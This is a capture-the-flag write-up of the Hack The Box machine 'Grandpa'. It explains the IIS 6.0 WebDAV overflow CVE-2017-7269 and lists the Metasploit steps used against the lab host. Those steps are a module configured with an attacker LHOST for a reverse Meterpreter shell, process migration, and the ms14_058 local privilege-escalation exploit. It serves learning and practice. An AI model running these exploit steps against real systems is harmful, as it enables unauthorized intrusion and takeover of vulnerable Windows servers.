# Grandpa — Hack The Box Write-up

**Difficulty:** Easy  
**OS:** Windows  
**Approach:** Solved without write-up help for the first hour. This document is a structured version of the session notes.

---

## Target

| Role | Address |
|---|---|
| Target | `10.129.95.233` |
| Attacker (HTB VPN, `tun0`) | `10.10.14.191` |

---

## 1. Reconnaissance

Nmap is the first step so open ports, services, and versions are known before anything else.

### Command

```bash
nmap -sV -sC 10.129.95.233
```

Flags:

- `-sC` — run Nmap default scripts
- `-sV` — detect service versions
- `-oN nmap.txt` — save the scan so it does not have to be re-run

The first scan was not saved. Re-run with `-oN nmap.txt` to keep the output.

### Result

```
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-21 10:19 CST
Nmap scan report for 10.129.95.233
Host is up (0.13s latency).
Not shown: 999 filtered tcp ports (no-response)
PORT   STATE SERVICE VERSION
80/tcp open  http    Microsoft IIS httpd 6.0
|_http-title: Under Construction
| http-webdav-scan:
|   Allowed Methods: OPTIONS, TRACE, GET, HEAD, COPY, PROPFIND, SEARCH, LOCK, UNLOCK
|   Server Type: Microsoft-IIS/6.0
|   WebDAV type: Unknown
|   Server Date: Mon, 21 Dec 2026 16:20:11 GMT
|_  Public Options: OPTIONS, TRACE, GET, HEAD, DELETE, PUT, POST, COPY, MOVE, MKCOL, PROPFIND, PROPPATCH, LOCK, UNLOCK, SEARCH
|_http-server-header: Microsoft-IIS/6.0
| http-methods:
|_  Potentially risky methods: TRACE COPY PROPFIND SEARCH LOCK UNLOCK DELETE PUT MOVE MKCOL PROPPATCH
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 27.19 seconds
```

### What stands out

- Only **TCP 80** is open.
- Service: **Microsoft IIS httpd 6.0**.
- Page title: **Under Construction**.
- WebDAV is enabled. Nmap lists risky methods: `TRACE`, `COPY`, `PROPFIND`, `SEARCH`, `LOCK`, `UNLOCK`, `DELETE`, `PUT`, `MOVE`, `MKCOL`, `PROPPATCH`.
- OS hint: Windows.

---

## 2. What Microsoft IIS is

**Microsoft IIS** (Internet Information Services) hosts websites, web applications, and related services on NT-based Windows systems, on the internet or an intranet.

It is commonly paired with:

- Windows security models (for example Active Directory authentication)
- request filtering
- TLS/SSL

On Linux the closest equivalents are Nginx and Apache. The presence of IIS does not by itself mean Active Directory is reachable, but it is a Windows web stack and a reasonable place to look for privilege or host access.

Browsing port 80 shows an **Under Construction** page. The notes say access beyond that page appears to require the website administrator. Manual browsing of the site found nothing else useful.

---

## 3. Question — IIS version

**Which version of Microsoft IIS is running on TCP port 80?**

**Answer:** `6.0` (from the Nmap service detection).

---

## 4. Vulnerability research (IIS 6.0)

Searching the IIS 6.0 version turned up a Trend Micro write-up:

- https://www.trendmicro.com/fr_fr/research/17/c/iis-6-0-vulnerability-leads-code-execution.html
- CVE page: http://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-7269

### CVE-2017-7269

A remote attacker can abuse the **IIS WebDAV** component with a crafted **PROPFIND** request. The bug is a **buffer overflow** in how IIS 6.0 handles a specially formatted **`If`** header. Successful exploitation leads to **arbitrary code execution**. The same issue was also associated with denial-of-service.

Notes from the session:

- The overflow is in length handling of the `If` header inside a `PROPFIND` request (the function named in the HTB question is `ScStoragePathFromUrl`).
- Microsoft had stopped updates for old systems such as **Windows Server 2003**, so those hosts were not patched. The practical mitigation on unpatched systems was to **disable WebDAV**. Later IIS versions shipped with the fix.
- Nmap already flagged the WebDAV methods that make this relevant, especially `PROPFIND`.

### WebDAV

**WebDAV** (Web Distributed Authoring and Versioning) extends HTTP so clients can do remote content authoring. In practice it is network file sharing over HTTP: create, move, copy, lock, and list files on the server.

### PROPFIND

Standard HTTP has methods such as `GET` (download) and `POST` (send data). WebDAV adds **PROPFIND** (Property Find) so a client can ask for metadata instead of the file body.

It can return things like:

- file size
- creation date
- last modified time
- author
- whether the item is a folder or a document

Opening a remote WebDAV folder in Windows File Explorer or macOS Finder sends `PROPFIND` so the client can list the directory the way it would a local drive.

### The `If` header

HTTP headers are extra instructions on a request. The WebDAV **`If`** header states a condition that must be true before the server fulfills the request.

It is used to check:

- **Lock tokens.** A user locks a file while editing so someone else does not overwrite it. The `If` header proves the client holds the active lock token.
- **ETags.** An ETag is a version fingerprint. The header asks whether the file changed since the client last saw it.

If the lock token or ETag does not match, the server rejects the request with **412 Precondition Failed**. That avoids accidental data loss when several people edit the same share.

### How they meet in CVE-2017-7269

A normal request combines the method and the header:

```http
PROPFIND /shared-folder/report.docx HTTP/1.1
Host: example.com
If: <http://example.com> (<opaquelocktoken:12345>)
```

What should happen: IIS 6.0 reads the URL inside the `If` header to check the lock status of the resource.

What went wrong: IIS 6.0 allocated a **fixed-size buffer** for that URL, assuming a normal maximum path length. An abnormally long URL inside the `If` header (two long resource tags) wrote past that buffer. That is a classic buffer overflow, and it can overwrite memory and run attacker-controlled code.

---

## 5. Question — 2017 CVE

**Which 2017 CVE abuses a buffer overflow in the `ScStoragePathFromUrl` function in that IIS version, allowing remote attackers to execute arbitrary code?**

**Answer:** `CVE-2017-7269`

---

## 6. Initial access — Metasploit

Check whether Metasploit already has a module for the CVE.

```bash
msfconsole
```

Search by CVE (the function name or the service also works):

```text
search cve-2017-7269
```

Module found:

```text
0  exploit/windows/iis/iis_webdav_scstoragepathfromurl  2017-03-26  manual  Yes
   Microsoft IIS WebDav ScStoragePathFromUrl Overflow
```

### Setup

```text
use 0
show options
```

Set:

| Option | Value |
|---|---|
| `RHOSTS` | `10.129.95.233` |
| `LHOST` | `10.10.14.191` (VPN address on `tun0`, from `ifconfig`) |
| `TARGETURI` | URI of the page that was opened |

Then:

```text
run
```

That returns a **Meterpreter** session. The session lands as a low-privilege service account, not as Administrator.

---

## 7. Privilege escalation

From the Meterpreter session, `local_exploit_suggester` was used. The check results recorded in the session:

```text
msf6 post(multi/recon/local_exploit_suggester) > info

 #  Name                                              Potentially Vulnerable?  Check Result
 -  ----                                              -----------------------  ------------
 1  exploit/windows/local/ms10_015_kitrap0d           Yes                      The service is running, but could not be validated.
 2  exploit/windows/local/ms14_058_track_popup_menu   Yes                      The target appears to be vulnerable.
 3  exploit/windows/local/ms14_070_tcpip_ioctl        Yes                      The target appears to be vulnerable.
 4  exploit/windows/local/ms15_051_client_copy_image  Yes                      The target appears to be vulnerable.
 5  exploit/windows/local/ms16_016_webdav             Yes                      The service is running, but could not be validated.
 6  exploit/windows/local/ppr_flatten_rec             Yes                      The target appears to be vulnerable.
```

`exploit/windows/local/ms14_070_tcpip_ioctl` was tried first and **did not work**.

### Migrate before trusting the session

`getuid` and a stable privilege escalation need a process the current token can migrate into.

```text
meterpreter > migrate 732
[*] Migrating from 2208 to 732...
[-] Error running command migrate: Rex::RuntimeError Cannot migrate into this process (insufficient privileges)

meterpreter > migrate 1816
[*] Migrating from 2208 to 1816...
[*] Migration completed successfully.

meterpreter > getuid
Server username: NT AUTHORITY\NETWORK SERVICE
```

PID `732` could not be entered (insufficient privileges). PID `1816` worked. The identity at that point is **`NT AUTHORITY\NETWORK SERVICE`**.

### Working local exploit

Privilege escalation succeeded with:

```text
exploit/windows/local/ms14_058_track_popup_menu
```

---

## 8. Flags

After the local exploit, the flags were read from the usual Windows profile paths on this box:

| Flag | Path (as recorded) |
|---|---|
| User | `C:\Documents and Settings\Users\Harry` → `user.txt` |
| Root | `...\Administrator\Desktop` → root flag |

(The notes use the older `Documents and Settings` layout, which matches a pre-Vista Windows install such as Server 2003.)

---

## 9. Attack path (short)

```text
nmap -sV -sC
    → TCP 80, Microsoft IIS 6.0, WebDAV methods including PROPFIND
        → CVE-2017-7269 (buffer overflow in ScStoragePathFromUrl via the If header)
            → exploit/windows/iis/iis_webdav_scstoragepathfromurl
                → Meterpreter as NT AUTHORITY\NETWORK SERVICE
                    → migrate into a reachable process
                        → exploit/windows/local/ms14_058_track_popup_menu
                            → user.txt (Harry) and Administrator Desktop flag
```

---

## 10. Takeaways

- Save Nmap output (`-oN`) on the first run.
- IIS 6.0 plus WebDAV (`PROPFIND`, `PUT`, `MOVE`, locks) is the whole initial-access story. The bug is not “HTTP is open”; it is a fixed buffer on the WebDAV `If` header inside `PROPFIND`.
- Unpatched Server 2003-era IIS had no Microsoft fix. Disabling WebDAV was the mitigation.
- The first shell is **NETWORK SERVICE**, not SYSTEM or Administrator. Migrate into a process the token can enter, then run a local exploit. The first suggester hit (`ms14_070_tcpip_ioctl`) failed; **`ms14_058_track_popup_menu`** worked.
- User flag lives under Harry’s profile; the second flag is on the Administrator desktop.

---

## References used during the session

- Nmap scan of `10.129.95.233`
- Trend Micro, IIS 6.0 WebDAV code execution: https://www.trendmicro.com/fr_fr/research/17/c/iis-6-0-vulnerability-leads-code-execution.html
- MITRE CVE-2017-7269: http://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-7269
- Metasploit module: `exploit/windows/iis/iis_webdav_scstoragepathfromurl`
- Local module that worked: `exploit/windows/local/ms14_058_track_popup_menu`
